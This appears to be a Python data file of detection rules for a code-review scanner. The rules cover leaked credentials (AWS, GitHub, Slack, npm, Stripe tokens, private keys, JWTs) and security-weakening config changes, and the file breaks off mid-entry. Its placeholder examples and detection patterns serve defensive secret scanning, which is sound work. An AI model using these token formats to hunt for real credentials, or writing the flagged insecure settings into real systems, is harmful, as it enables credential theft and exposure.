"""Pack content for the code and config review pack (PREREG-PLATFORM-P4):
the catalogue drafted from public sources (platform_bench/p4/code_catalogue.py,
checker 0 failures), frozen here. Data only; umbra_platform/packs/code/scanner.py
executes it."""
"""P4 code and config change catalogue (draft detection content for Umbra).

Plain data tables only. A language agnostic change-review pack reads these
constants: files are treated as text and token streams, and key/value config
formats (YAML, JSON, TOML, INI, .env, HCL, XML properties, k8s manifests) are
flattened by format neutral heuristics into (normalised_key, normalised_value)
pairs. No per-language parser or AST is used anywhere.

Every example value in this file is a fake placeholder. Positive examples are
written as split string literals so the raw text of this file does not itself
match any secret format. Synthetic data only.
"""

# ---------------------------------------------------------------------------
# Shared normalisation contract (what the engine does before matching)
# ---------------------------------------------------------------------------

KEY_NORMALISATION = [
    "Flatten nesting into a dotted path: YAML/JSON/TOML tables, INI [section], HCL blocks, XML element path and k8s spec trees all become a.b.c",
    "Array indices are dropped from the path (containers[0].securityContext becomes containers.security_context)",
    "camelCase and PascalCase are split into snake_case (insecureSkipVerify becomes insecure_skip_verify)",
    "Hyphens, spaces and double underscores become a single underscore; everything is lowercased",
    "Env style keys (NODE_TLS_REJECT_UNAUTHORIZED) are lowercased and kept as one path segment",
    "XML properties: <prop name=K>V</prop>, <K>V</K> and K=V attribute forms all yield (K, V)",
    "HCL: resource and block labels are kept as path segments (aws_s3_bucket.acl)",
]

VALUE_NORMALISATION = [
    "Strip surrounding quotes and whitespace; lowercase",
    "Lists and tuples become comma joined strings without brackets ([\"*\"] becomes *)",
    "Booleans in any spelling (True, yes, on, 1) are kept as written but lowercased; predicates below accept every spelling",
    "Interpolations (${VAR}, {{ .Values.x }}, %(x)s) are kept verbatim so they never satisfy a literal predicate",
]

TRUTHY_RE = r"^(true|yes|y|on|1|enabled?|always)$"
FALSY_RE = r"^(false|no|n|off|0|disabled?|none|never|null)$"

# Placeholder allowlist shared by secret rules (case insensitive).
PLACEHOLDER_ALLOWLIST_RE = (
    r"(\$\{|\{\{|%\(|<[a-z_-]+>|\bchange_?me\b|example|placeholder|your[_-]|"
    r"x{4,}|\bdummy\b|\bfake\b|\bredacted\b|\*{3,}|process\.env|os\.environ|getenv|"
    r"vault:|secretkeyref|\btest(ing)?_?(key|token|secret)\b)"
)

# ---------------------------------------------------------------------------
# Sources (public)
# ---------------------------------------------------------------------------

SRC_GITLEAKS = "https://github.com/gitleaks/gitleaks/blob/master/config/gitleaks.toml"
SRC_TRUFFLEHOG = "https://github.com/trufflesecurity/trufflehog/tree/main/pkg/detectors"
SRC_GH_PATTERNS = "https://docs.github.com/en/code-security/secret-scanning/introduction/supported-secret-scanning-patterns"
SRC_GH_TOKEN_FORMAT = "https://github.blog/engineering/platform-security/behind-githubs-new-authentication-token-formats/"
SRC_AWS_IDS = "https://docs.aws.amazon.com/IAM/latest/UserGuide/reference_identifiers.html#identifiers-unique-ids"
SRC_AWS_KEYS = "https://docs.aws.amazon.com/IAM/latest/UserGuide/id_credentials_access-keys.html"
SRC_SLACK = "https://api.slack.com/authentication/token-types"
SRC_SLACK_HOOK = "https://api.slack.com/messaging/webhooks"
SRC_PEM = "https://datatracker.ietf.org/doc/html/rfc7468"
SRC_JWT = "https://datatracker.ietf.org/doc/html/rfc7519"
SRC_GOOGLE_KEY = "https://cloud.google.com/docs/authentication/api-keys"
SRC_STRIPE = "https://docs.stripe.com/keys"
SRC_NPM = "https://github.blog/changelog/2021-09-23-npm-has-a-new-access-token-format/"
SRC_GITLAB = "https://docs.gitlab.com/ee/security/token_overview.html"
SRC_DETECT_SECRETS = "https://github.com/Yelp/detect-secrets"
SRC_CWE798 = "https://cwe.mitre.org/data/definitions/798.html"

SRC_PSS = "https://kubernetes.io/docs/concepts/security/pod-security-standards/"
SRC_CHECKOV = "https://www.checkov.io/5.Policy%20Index/all.html"
SRC_TRIVY = "https://avd.aquasec.com/misconfig/"
SRC_CWE295 = "https://cwe.mitre.org/data/definitions/295.html"
SRC_NODE_TLS = "https://nodejs.org/api/cli.html#node_tls_reject_unauthorizedvalue"
SRC_GO_TLS = "https://pkg.go.dev/crypto/tls#Config"
SRC_KUBECONFIG = "https://kubernetes.io/docs/reference/config-api/kubeconfig.v1/"
SRC_DJANGO_DEBUG = "https://docs.djangoproject.com/en/stable/ref/settings/#debug"
SRC_CWE489 = "https://cwe.mitre.org/data/definitions/489.html"
SRC_CORS = "https://developer.mozilla.org/en-US/docs/Web/HTTP/CORS"
SRC_CWE942 = "https://cwe.mitre.org/data/definitions/942.html"
SRC_S3_ACL = "https://docs.aws.amazon.com/AmazonS3/latest/userguide/acl-overview.html#canned-acl"
SRC_S3_BPA = "https://docs.aws.amazon.com/AmazonS3/latest/userguide/access-control-block-public-access.html"
SRC_GCS_PUBLIC = "https://cloud.google.com/storage/docs/access-control/making-data-public"
SRC_CWE778 = "https://cwe.mitre.org/data/definitions/778.html"
SRC_CWE311 = "https://cwe.mitre.org/data/definitions/311.html"
SRC_PG_SSL = "https://www.postgresql.org/docs/current/libpq-ssl.html"
SRC_NIST_63B = "https://pages.nist.gov/800-63-3/sp800-63b.html"
SRC_CWE521 = "https://cwe.mitre.org/data/definitions/521.html"
SRC_CWE614 = "https://cwe.mitre.org/data/definitions/614.html"
SRC_CWE1004 = "https://cwe.mitre.org/data/definitions/1004.html"
SRC_CWE352 = "https://cwe.mitre.org/data/definitions/352.html"
SRC_K8S_CAPS = "https://kubernetes.io/docs/tasks/configure-pod-container/security-context/"
SRC_CIS_DOCKER = "https://www.cisecurity.org/benchmark/docker"
SRC_CWE306 = "https://cwe.mitre.org/data/definitions/306.html"

SRC_SLSA = "https://slsa.dev/spec/v1.0/threats"
SRC_OSSF_SCORECARD = "https://github.com/ossf/scorecard/blob/main/docs/checks.md"
SRC_NPM_SCRIPTS = "https://docs.npmjs.com/cli/v10/using-npm/scripts"
SRC_PIP_INDEX = "https://pip.pypa.io/en/stable/cli/pip_install/#package-index-options"
SRC_PIP_HASH = "https://pip.pypa.io/en/stable/topics/secure-installs/"
SRC_DEP_CONFUSION = "https://medium.com/@alex.birsan/dependency-confusion-4a5d60fec610"
SRC_CARGO_BUILD = "https://doc.rust-lang.org/cargo/reference/build-scripts.html"
SRC_COMPOSER_SCRIPTS = "https://getcomposer.org/doc/articles/scripts.md"
SRC_MSBUILD_EXEC = "https://learn.microsoft.com/en-us/visualstudio/msbuild/exec-task"
SRC_GHA_HARDEN = "https://docs.github.com/en/actions/security-for-github-actions/security-guides/security-hardening-for-github-actions"
SRC_GHA_PWN = "https://securitylab.github.com/resources/github-actions-preventing-pwn-requests/"
SRC_GOMOD_REPLACE = "https://go.dev/ref/mod#go-mod-file-replace"
SRC_DOCKER_DIGEST = "https://docs.docker.com/reference/dockerfile/#from"
SRC_ATTACK_T1195 = "https://attack.mitre.org/techniques/T1195/002/"
SRC_GIT_SUBMODULE = "https://git-scm.com/docs/gitmodules"

SRC_TROJAN = "https://trojansource.codes/"
SRC_CVE_BIDI = "https://nvd.nist.gov/vuln/detail/CVE-2021-42574"
SRC_CVE_HOMO = "https://nvd.nist.gov/vuln/detail/CVE-2021-42694"
SRC_TR39 = "https://www.unicode.org/reports/tr39/"
SRC_GH_BIDI = "https://github.blog/changelog/2021-10-31-warning-about-bidirectional-unicode-text/"
SRC_ATTACK_T1027 = "https://attack.mitre.org/techniques/T1027/"
SRC_XZ = "https://nvd.nist.gov/vuln/detail/CVE-2024-3094"

SRC_OWASP_CMDI = "https://cheatsheetseries.owasp.org/cheatsheets/OS_Command_Injection_Defense_Cheat_Sheet.html"
SRC_OWASP_DESER = "https://cheatsheetseries.owasp.org/cheatsheets/Deserialization_Cheat_Sheet.html"
SRC_CWE95 = "https://cwe.mitre.org/data/definitions/95.html"
SRC_CWE78 = "https://cwe.mitre.org/data/definitions/78.html"
SRC_CWE502 = "https://cwe.mitre.org/data/definitions/502.html"
SRC_SEMGREP_RULES = "https://github.com/semgrep/semgrep-rules"
SRC_PY_PICKLE = "https://docs.python.org/3/library/pickle.html"
SRC_PYYAML = "https://github.com/yaml/pyyaml/wiki/PyYAML-yaml.load(input)-Deprecation"
SRC_RUBY_MARSHAL = "https://docs.ruby-lang.org/en/master/Marshal.html"
SRC_PHP_UNSER = "https://www.php.net/manual/en/function.unserialize.php"
SRC_BINFMT = "https://learn.microsoft.com/en-us/dotnet/standard/serialization/binaryformatter-security-guide"
SRC_ATTACK_T1059 = "https://attack.mitre.org/techniques/T1059/"
SRC_ATTACK_T1071 = "https://attack.mitre.org/techniques/T1071/"

SRC_GH_CODEOWNERS = "https://docs.github.com/en/repositories/managing-your-repositorys-settings-and-features/customizing-your-repository/about-code-owners"
SRC_GH_RULESETS = "https://docs.github.com/en/repositories/configuring-branches-and-merges-in-your-repository/managing-rulesets/about-rulesets"
SRC_GH_FORCEPUSH = "https://docs.github.com/en/webhooks/webhook-events-and-payloads#push"
SRC_ATTACK_T1565 = "https://attack.mitre.org/techniques/T1565/"
SRC_SOLARWINDS = "https://www.cisa.gov/news-events/cybersecurity-advisories/aa20-352a"
SRC_INSIDER_CERT = "https://insights.sei.cmu.edu/library/common-sense-guide-to-mitigating-insider-threats-seventh-edition/"
SRC_GIT_LFS = "https://git-lfs.com/"

# ---------------------------------------------------------------------------
# Shared path sets
# ---------------------------------------------------------------------------

MANIFEST_PATH_RE = (
    r"(^|/)(package\.json|\.npmrc|\.yarnrc(\.yml)?|bunfig\.toml|requirements[^/]*\.(txt|in)|"
    r"constraints[^/]*\.txt|Pipfile|pyproject\.toml|setup\.cfg|setup\.py|pip\.conf|pip\.ini|\.pypirc|"
    r"poetry\.toml|pom\.xml|settings\.xml|build\.gradle(\.kts)?|settings\.gradle(\.kts)?|"
    r"gradle\.properties|go\.mod|Cargo\.toml|\.cargo/config(\.toml)?|Gemfile|[^/]+\.gemspec|"
    r"[^/]+\.(csproj|fsproj|vbproj)|Directory\.(Build|Packages)\.props|NuGet\.Config|"
    r"packages\.config|composer\.json|mix\.exs|pubspec\.yaml|Podfile|Package\.swift|deps\.edn|"
    r"project\.clj|build\.sbt|conanfile\.(txt|py)|vcpkg\.json)$"
)

CI_PATH_RE = (
    r"(^|/)(\.github/workflows/[^/]+\.ya?ml|\.github/actions/.+|action\.ya?ml|\.gitlab-ci\.yml|"
    r"\.gitlab/ci/.+|Jenkinsfile[^/]*|azure-pipelines[^/]*\.ya?ml|\.azure-pipelines/.+|"
    r"\.circleci/config\.ya?ml|bitbucket-pipelines\.yml|\.travis\.yml|\.drone\.ya?ml|"
    r"\.buildkite/.+|buildkite\.ya?ml|cloudbuild\.ya?ml|buildspec\.ya?ml|\.tekton/.+|"
    r"appveyor\.yml|\.woodpecker\.ya?ml|\.woodpecker/.+)$"
)

LOCKFILE_MANIFESTS = {
    "package-lock.json": ["package.json"],
    "npm-shrinkwrap.json": ["package.json"],
    "yarn.lock": ["package.json"],
    "pnpm-lock.yaml": ["package.json", "pnpm-workspace.yaml"],
    "bun.lockb": ["package.json"],
    "bun.lock": ["package.json"],
    "Pipfile.lock": ["Pipfile"],
    "poetry.lock": ["pyproject.toml"],
    "uv.lock": ["pyproject.toml"],
    "pdm.lock": ["pyproject.toml"],
    "Gemfile.lock": ["Gemfile"],
    "Cargo.lock": ["Cargo.toml"],
    "go.sum": ["go.mod"],
    "composer.lock": ["composer.json"],
    "packages.lock.json": ["*.csproj", "*.fsproj", "Directory.Packages.props"],
    "gradle.lockfile": ["build.gradle", "build.gradle.kts"],
    "mix.lock": ["mix.exs"],
    "pubspec.lock": ["pubspec.yaml"],
    "Podfile.lock": ["Podfile"],
    "Package.resolved": ["Package.swift"],
}

TEST_PATH_RE = (
    r"((^|/)(tests?|__tests__|spec|specs|testing|test_?data)/|"
    r"(_test|\.test|\.spec|_spec|Tests?|Spec)\.[A-Za-z0-9]+$|(^|/)test_[^/]+$)"
)

GENERATED_OR_VENDORED_PATH_RE = (
    r"(^|/)(vendor|third_party|thirdparty|external|node_modules|bower_components|dist|build|out|"
    r"target|generated|gen|__generated__|\.yarn)/|"
    r"\.(min\.(js|css|mjs)|map|pb\.go|g\.dart|designer\.cs|lock)$|_pb2(_grpc)?\.py$"
)

# ---------------------------------------------------------------------------
# SIGNALS
# Each dict carries the required descriptive fields, plus:
#   rule_style: True when a deterministic "match" spec exists (twins are checked)
#   match: machine readable spec, kind selects the evaluator:
#     line_regex   regex on an added line; optional allowlist_regex, min_entropy
#                  (Shannon bits per char over entropy_group), path_exclude_regex
#     kv           key_regex on normalised key, value_regex on normalised value,
#                  optional key_exclude_regex, path_regex
#     path_line    path_regex on file path and optional line_regex on added line,
#                  optional change_type ("added")
#     lockfile_pair  lockfile changed while no companion manifest changed
#     pin_removed  removed_regex matched the removed line and pinned_regex does
#                  not match the added line for the same dependency
#     line_length  min_line_length on a single added line, path_exclude_regex
#     lexicon      category name in DANGEROUS_CALL_LEXICON, per detected language
#     test_deletion  test path deleted (not renamed) while non test code modified
#   flags: list of re flag names to compile every regex in match with
#   positive_example: an input that must fire (fake, split so this file is clean)
# ---------------------------------------------------------------------------

SIGNALS = [
    # ======================= SECRET =======================
    {
        "id": "secret.aws_access_key_id",
        "family": "SECRET",
        "what": "AWS access key id added (AKIA long term, ASIA temporary, plus ABIA/ACCA/A3T prefixes)",
        "why_risky": "Key id plus a nearby secret gives programmatic AWS access; repos are cloned and mirrored, so a committed key must be treated as leaked (CWE-798)",
        "language_agnostic_how": "Regex over every added line of every text file; no knowledge of the surrounding language needed",
        "fields_needed": ["path", "added_line", "line_number", "commit_sha", "author"],
        "benign_twins": ["AWS documentation example key ending in EXAMPLE", "a scanner constant holding only the 4 char prefix"],
        "source": [SRC_AWS_IDS, SRC_GITLEAKS, SRC_GH_PATTERNS],
        "rule_style": True,
        "flags": [],
        "match": {
            "kind": "line_regex",
            "regex": r"\b((?:A3T[A-Z0-9]|AKIA|ASIA|ABIA|ACCA)[A-Z2-7]{16})\b",
            "allowlist_regex": r"EXAMPLE\b",
        },
        "positive_example": {"line": "aws_access_key_id = " + "AKIA" + "ZZZZFAKEFAKEFAKE"},
    },
    {
        "id": "secret.aws_secret_access_key",
        "family": "SECRET",
        "what": "40 char AWS secret access key assigned to a key named like aws_secret_access_key",
        "why_risky": "Second half of the AWS credential pair; with the key id it grants full API access",
        "language_agnostic_how": "Key name anchored regex works for env, INI (~/.aws/credentials), YAML, JSON, HCL and code assignments alike",
        "fields_needed": ["path", "added_line"],
        "benign_twins": ["variable reference ${AWS_SECRET_ACCESS_KEY}", "AWS docs example secret ending in EXAMPLEKEY"],
        "source": [SRC_AWS_KEYS, SRC_GITLEAKS, SRC_TRUFFLEHOG],
        "rule_style": True,
        "flags": ["IGNORECASE"],
        "match": {
            "kind": "line_regex",
            "regex": r"aws_?(?:secret_?access_?key|secret_?key)[\"']?\s*(?:=|:|:=|=>)\s*[\"']?([A-Za-z0-9/+=]{40})(?![A-Za-z0-9/+=])",
            "allowlist_regex": r"EXAMPLE",
            "min_entropy": 3.5,
            "entropy_group": 1,
        },
        "positive_example": {"line": "aws_secret_access_key = " + "Fk8vR3nT1wX6yL0p" + "K4mJ9qZ2bC7dN5hG3sT8Wq1Z"},
    },
    {
        "id": "secret.github_token_classic",
        "family": "SECRET",
        "what": "GitHub token with documented prefix: ghp_ (PAT), gho_ (OAuth), ghu_ (user to server), ghs_ (server to server), ghr_ (refresh)",
        "why_risky": "Grants repository and org access, often including write to other repos and Actions secrets",
        "language_agnostic_how": "Prefix plus fixed length body regex on added lines",
        "fields_needed": ["path", "added_line"],
        "benign_twins": ["a constant holding only the prefix string ghp_ in a secret scanner", "the word ghp_ in prose"],
        "source": [SRC_GH_TOKEN_FORMAT, SRC_GH_PATTERNS, SRC_GITLEAKS],
        "rule_style": True,
        "flags": [],
        "match": {"kind": "line_regex", "regex": r"\bgh[pousr]_[A-Za-z0-9]{36}\b"},
        "positive_example": {"line": "token: " + "ghp_" + "F" * 36},
    },
    {
        "id": "secret.github_fine_grained_pat",
        "family": "SECRET",
        "what": "GitHub fine grained personal access token (github_pat_ prefix, 82 char body)",
        "why_risky": "Scoped but still a live credential for repos and org resources",
        "language_agnostic_how": "Prefix plus length regex on added lines",
        "fields_needed": ["path", "added_line"],
        "benign_twins": ["docs line mentioning github_pat_ tokens without a body"],
        "source": [SRC_GH_PATTERNS, SRC_GITLEAKS],
        "rule_style": True,
        "flags": [],
        "match": {"kind": "line_regex", "regex": r"\bgithub_pat_\w{82}\b"},
        "positive_example": {"line": "GH_TOKEN=" + "github_" + "pat_" + "F" * 82},
    },
    {
        "id": "secret.slack_token",
        "family": "SECRET",
        "what": "Slack token (xoxb bot, xoxp user, xoxa, xoxr refresh, xoxs, xoxe)",
        "why_risky": "Reads and posts in workspace channels, enables phishing from a trusted bot identity and data exfiltration",
        "language_agnostic_how": "Prefix regex with minimum body length on added lines",
        "fields_needed": ["path", "added_line"],
        "benign_twins": ["placeholder xoxb-your-token-here in a README"],
        "source": [SRC_SLACK, SRC_GITLEAKS, SRC_GH_PATTERNS],
        "rule_style": True,
        "flags": [],
        "match": {
            "kind": "line_regex",
            "regex": r"\bxox[abposre]-[0-9A-Za-z-]{20,}",
            "allowlist_regex": PLACEHOLDER_ALLOWLIST_RE,
        },
        "positive_example": {"line": "SLACK_BOT_TOKEN=" + "xox" + "b-0000000000-0000000000-Q7kLm2Np9Rs4Tv"},
    },
    {
        "id": "secret.slack_webhook",
        "family": "SECRET",
        "what": "Slack incoming webhook URL",
        "why_risky": "Anyone with the URL can post into the channel; used for phishing and alert spoofing",
        "language_agnostic_how": "URL shape regex on added lines",
        "fields_needed": ["path", "added_line"],
        "benign_twins": ["docs link to https://api.slack.com/messaging/webhooks"],
        "source": [SRC_SLACK_HOOK, SRC_GITLEAKS],
        "rule_style": True,
        "flags": [],
        "match": {
            "kind": "line_regex",
            "regex": r"https://hooks\.slack\.com/(?:services|workflows)/T[A-Z0-9]{8,}/[AB][A-Z0-9]{8,}/[A-Za-z0-9]{20,}",
        },
        "positive_example": {"line": "url = \"https://hooks.slack." + "com/services/T00000000/B00000000/FAKEfakeFAKEfakeFAKEfake\""},
    },
    {
        "id": "secret.private_key_pem",
        "family": "SECRET",
        "what": "PEM private key header (RSA, EC, DSA, OPENSSH, ENCRYPTED, PGP PRIVATE KEY BLOCK)",
        "why_risky": "Private keys authenticate servers, sign code or decrypt traffic; a committed key is compromised",
        "language_agnostic_how": "RFC 7468 armour label regex on added lines; works in any file including heredocs and string literals",
        "fields_needed": ["path", "added_line"],
        "benign_twins": ["PUBLIC KEY header", "CERTIFICATE header"],
        "source": [SRC_PEM, SRC_GITLEAKS],
        "rule_style": True,
        "flags": [],
        "match": {"kind": "line_regex", "regex": r"-----BEGIN[ A-Z0-9_-]{0,100}PRIVATE KEY(?: BLOCK)?-----"},
        "positive_example": {"line": "-----BEGIN RSA " + "PRIVATE KEY-----"},
    },
    {
        "id": "secret.jwt",
        "family": "SECRET",
        "what": "JSON Web Token shape: three base64url segments, the first two starting eyJ (a JSON object)",
        "why_risky": "Bearer tokens are often long lived service tokens; anyone holding one can act as the subject",
        "language_agnostic_how": "Shape regex on added lines; optional decode of header to confirm alg field",
        "fields_needed": ["path", "added_line"],
        "benign_twins": ["Authorization: Bearer <token> placeholder", "JWT with alg none in a unit test fixture (path down ranked)"],
        "source": [SRC_JWT, SRC_GITLEAKS],
        "rule_style": True,
        "flags": [],
        "match": {
            "kind": "line_regex",
            "regex": r"\beyJ[A-Za-z0-9_-]{10,}\.eyJ[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]{10,}",
        },
        "positive_example": {"line": "token = \"" + "eyJhbGciOiJub25lIn0" + "." + "eyJzdWIiOiJmYWtlIn0" + ".ZmFrZXNpZ25hdHVyZQ\""},
    },
    {
        "id": "secret.google_api_key",
        "family": "SECRET",
        "what": "Google API key (AIza prefix, 39 chars total)",
        "why_risky": "Billable API access; unrestricted keys can be abused for quota theft",
        "language_agnostic_how": "Prefix plus length regex on added lines",
        "fields_needed": ["path", "added_line"],
        "benign_twins": ["a comment explaining keys start with AIza"],
        "source": [SRC_GOOGLE_KEY, SRC_GITLEAKS, SRC_GH_PATTERNS],
        "rule_style": True,
        "flags": [],
        "match": {"kind": "line_regex", "regex": r"\bAIza[0-9A-Za-z_-]{35}\b"},
        "positive_example": {"line": "apiKey: \"" + "AIza" + "F" * 35 + "\""},
    },
    {
        "id": "secret.stripe_live_key",
        "family": "SECRET",
        "what": "Stripe live secret or restricted key (sk_live_, rk_live_)",
        "why_risky": "Direct access to payments, refunds and customer data",
        "language_agnostic_how": "Prefix regex on added lines; test mode keys deliberately excluded",
        "fields_needed": ["path", "added_line"],
        "benign_twins": ["sk_test_ key in a sandbox config"],
        "source": [SRC_STRIPE, SRC_GITLEAKS],
        "rule_style": True,
        "flags": [],
        "match": {"kind": "line_regex", "regex": r"\b(?:sk|rk)_live_[0-9A-Za-z]{24,99}\b"},
        "positive_example": {"line": "STRIPE_KEY=" + "sk_" + "live_" + "F" * 24},
    },
    {
        "id": "secret.npm_token",
        "family": "SECRET",
        "what": "npm access token (npm_ prefix, 36 char body), often in .npmrc _authToken",
        "why_risky": "Publish rights to packages: a direct supply chain compromise path",
        "language_agnostic_how": "Prefix regex on added lines",
        "fields_needed": ["path", "added_line"],
        "benign_twins": ["//registry.npmjs.org/:_authToken=${NPM_TOKEN}"],
        "source": [SRC_NPM, SRC_GITLEAKS],
        "rule_style": True,
        "flags": [],
        "match": {"kind": "line_regex", "regex": r"\bnpm_[A-Za-z0-9]{36}\b"},
        "positive_example": {"line": "//registry.npmjs.org/:_authToken=" + "npm_" + "F" * 36},
    },
    {
        "id": "secret.gitlab_pat",
        "family": "SECRET",
        "what": "GitLab personal access token (glpat- prefix)",
        "why_risky": "API and repository access on the GitLab instance",
        "language_agnostic_how": "Prefix regex on added lines",
        "fields_needed": ["path", "added_line"],
        "benign_twins": ["docs line describing the glpat- prefix"],
        "source": [SRC_GITLAB, SRC_GITLEAKS],
        "rule_style": True,
        "flags": [],
        "match": {"kind": "line_regex", "regex": r"\bglpat-[0-9A-Za-z_-]{20,}\b"},
        "positive_example": {"line": "GITLAB_TOKEN=" + "glpat" + "-" + "F" * 20},
    },
    {
        "id": "secret.connection_string_password",
        "family": "SECRET",
        "what": "Database or broker URI with inline user:password@host",
        "why_risky": "Embedded credentials for data stores",
        "language_agnostic_how": "Scheme anchored URI regex, placeholder allowlist on the password part",
        "fields_needed": ["path", "added_line"],
        "benign_twins": ["URI with ${DB_PASSWORD} interpolation", "URI without credentials"],
        "source": [SRC_GITLEAKS, SRC_TRUFFLEHOG, SRC_CWE798],
        "rule_style": True,
        "flags": ["IGNORECASE"],
        "match": {
            "kind": "line_regex",
            "regex": r"\b(?:postgres(?:ql)?|mysql|mariadb|mongodb(?:\+srv)?|redis|rediss|amqps?|mssql|sqlserver)://[^:\s/@]+:([^@\s/]{3,})@[^\s/]+",
            "allowlist_regex": PLACEHOLDER_ALLOWLIST_RE + r"|:(password|pass|secret|pw)@",
        },
        "positive_example": {"line": "DATABASE_URL=postgres://app:" + "Fk8vR3nT1wX6" + "@db.internal.test:5432/app"},
    },
    {
        "id": "secret.generic_high_entropy_assignment",
        "family": "SECRET",
        "what": "High entropy quoted string assigned to a key named like password, secret, token, api_key, client_secret, private_key",
        "why_risky": "Catches credential formats with no fixed prefix (internal services, vendors without a registered format)",
        "language_agnostic_how": "Key name lexicon plus any assignment operator used across languages and config formats (=, :, :=, =>, <-), quoted value of 12+ chars, Shannon entropy gate, placeholder allowlist",
        "fields_needed": ["path", "added_line", "value_entropy", "path_class (test, docs, vendored)"],
        "benign_twins": ["password = \"changeme_placeholder\"", "password: \"${DB_PASSWORD}\"", "password = get_password()", "token_type = \"bearer\" (short, low entropy)"],
        "source": [SRC_GITLEAKS, SRC_DETECT_SECRETS, SRC_CWE798],
        "rule_style": True,
        "flags": ["IGNORECASE"],
        "match": {
            "kind": "line_regex",
            "regex": r"(?:password|passwd|pwd|secret|token|api_?key|apikey|access_?key|auth_?key|client_?secret|private_?key)[a-z0-9_.-]{0,20}[\"']?\s*(?:=|:|:=|=>|<-)\s*[\"']([^\"'\s]{12,})[\"']",
            "allowlist_regex": PLACEHOLDER_ALLOWLIST_RE,
            "min_entropy": 3.5,
            "entropy_group": 1,
        },
        "positive_example": {"line": "db_password = \"" + "Fk8vR3nT1wX6yL0pK4mJ" + "\""},
    },

    # ======================= CONFIG_WEAKEN =======================
    {
        "id": "config.tls_verify_disabled",
        "family": "CONFIG_WEAKEN",
        "what": "Certificate or hostname verification turned off via a verify style key set to a falsy value",
        "why_risky": "Enables man in the middle on outbound TLS (CWE-295)",
        "language_agnostic_how": "Flattened key ends in verify, ssl_verify, verify_ssl, strict_ssl, reject_unauthorized, check_certificate; value is falsy in any spelling. Same check covers NODE_TLS_REJECT_UNAUTHORIZED=0, requests verify: false, npm strict-ssl=false, git http.sslVerify false",
        "fields_needed": ["path", "normalised_key", "old_value", "new_value"],
        "benign_twins": ["verify: true", "email_verify_required: false (not TLS)"],
        "source": [SRC_CWE295, SRC_NODE_TLS, SRC_CHECKOV],
        "rule_style": True,
        "flags": ["IGNORECASE"],
        "match": {
            "kind": "kv",
            "key_regex": r"(^|[._])(ssl_?verify|tls_?verify|verify_?ssl|verify_?tls|verify_?certs?|verify_?certificates?|ssl_?cert_?verify|check_?certificate|strict_?ssl|cert_?verification|ssl_?verification|reject_?unauthorized|verify_?peer|verify_?host(name)?|verify)$",
            "value_regex": FALSY_RE,
        },
        "positive_example": {"key": "node_tls_reject_unauthorized", "value": "0"},
    },
    {
        "id": "config.tls_insecure_skip_verify",
        "family": "CONFIG_WEAKEN",
        "what": "Insecure or skip verify key set truthy (insecureSkipVerify, insecure-skip-tls-verify, allow_insecure, tls_insecure)",
        "why_risky": "Same as verify disabled, phrased with inverted polarity (CWE-295)",
        "language_agnostic_how": "Flattened key matches the inverted lexicon, value truthy. Covers Go tls.Config literal in YAML/HCL, kubeconfig, Traefik, Helm values",
        "fields_needed": ["path", "normalised_key", "old_value", "new_value"],
        "benign_twins": ["insecure_skip_verify: false"],
        "source": [SRC_GO_TLS, SRC_KUBECONFIG, SRC_CWE295],
        "rule_style": True,
        "flags": ["IGNORECASE"],
        "match": {
            "kind": "kv",
            "key_regex": r"(^|[._])(insecure_?skip_?(tls_?)?verify|skip_?(tls_?|ssl_?|cert_?)verif(y|ication)|allow_?insecure(_?(ssl|tls|connections?))?|tls_?insecure|ssl_?insecure|insecure)$",
            "value_regex": TRUTHY_RE,
        },
        "positive_example": {"key": "clusters.cluster.insecure_skip_tls_verify", "value": "true"},
    },
    {
        "id": "config.auth_required_off",
        "family": "CONFIG_WEAKEN",
        "what": "Authentication or authorization enable flag set falsy",
        "why_risky": "Exposes the service or admin surface without login (CWE-306)",
        "language_agnostic_how": "Flattened key like auth_enabled, require_auth, authentication_required, security_enabled, login_required; falsy value",
        "fields_needed": ["path", "normalised_key", "old_value", "new_value", "environment_hint_from_path"],
        "benign_twins": ["auth_enabled: true", "author_enabled: false (unrelated key, author not auth)"],
        "source": [SRC_CWE306, SRC_CHECKOV],
        "rule_style": True,
        "flags": ["IGNORECASE"],
        "match": {
            "kind": "kv",
            "key_regex": r"(^|[._])(auth(entication|orization|z|n)?_?(enabled|required|enforced)|require_?auth(entication|orization)?|enable_?auth(entication|orization)?|login_?required|security_?enabled|rbac_?enabled|enforce_?auth)$",
            "value_regex": FALSY_RE,
        },
        "positive_example": {"key": "server.security_enabled", "value": "false"},
    },
    {
        "id": "config.auth_bypass_on",
        "family": "CONFIG_WEAKEN",
        "what": "Anonymous access or auth bypass flag set truthy, or auth mode set to none",
        "why_risky": "Same impact as disabling auth, with inverted key naming",
        "language_agnostic_how": "Flattened key like disable_auth, anonymous_access, allow_anonymous, skip_auth, auth_disabled with truthy value",
        "fields_needed": ["path", "normalised_key", "new_value"],
        "benign_twins": ["allow_anonymous: false", "anonymous_usage_stats: true (telemetry, not auth)"],
        "source": [SRC_CWE306, SRC_CHECKOV],
        "rule_style": True,
        "flags": ["IGNORECASE"],
        "match": {
            "kind": "kv",
            "key_regex": r"(^|[._])(disable_?auth(entication|orization)?|anonymous(_?(access|auth|enabled|login))?|allow_?anonymous(_?access)?|skip_?auth(entication|orization)?|no_?auth|auth_?disabled|bypass_?auth)$",
            "value_regex": TRUTHY_RE,
        },
        "positive_example": {"key": "auth.anonymous_enabled", "value": "true"},
    },
    {
        "id": "config.debug_in_prod",
        "family": "CONFIG_WEAKEN",
        "what": "Debug or verbose error display enabled in a file whose path suggests production",
        "why_risky": "Leaks stack traces, settings and secrets; some frameworks expose interactive consoles in debug (CWE-489)",
        "language_agnostic_how": "Flattened key debug, app_debug, display_errors, dev_mode with truthy value, gated by a prod path regex (prod, production, live, release, main overlay)",
        "fields_needed": ["path", "normalised_key", "new_value"],
        "benign_twins": ["debug: true in config/dev.yaml", "log_level: debug in prod (verbosity, not debug mode)"],
        "source": [SRC_DJANGO_DEBUG, SRC_CWE489],
        "rule_style": True,
        "flags": ["IGNORECASE"],
        "match": {
            "kind": "kv",
            "key_regex": r"(^|[._])(debug|debug_?mode|app_?debug|flask_?debug|django_?debug|enable_?debug|display_?errors|show_?errors|dev_?mode|developer_?mode)$",
            "value_regex": TRUTHY_RE,
            "path_regex": r"(^|[/._-])(prod|production|prd|live|release)([/._-]|$)",
        },
        "positive_example": {"key": "app.debug", "value": "true", "path": "config/production.yaml"},
    },
    {
        "id": "config.cors_wildcard",
        "family": "CONFIG_WEAKEN",
        "what": "CORS allowed origins set to *",
        "why_risky": "Any site can read responses; combined with credentials or reflected origin it enables data theft (CWE-942)",
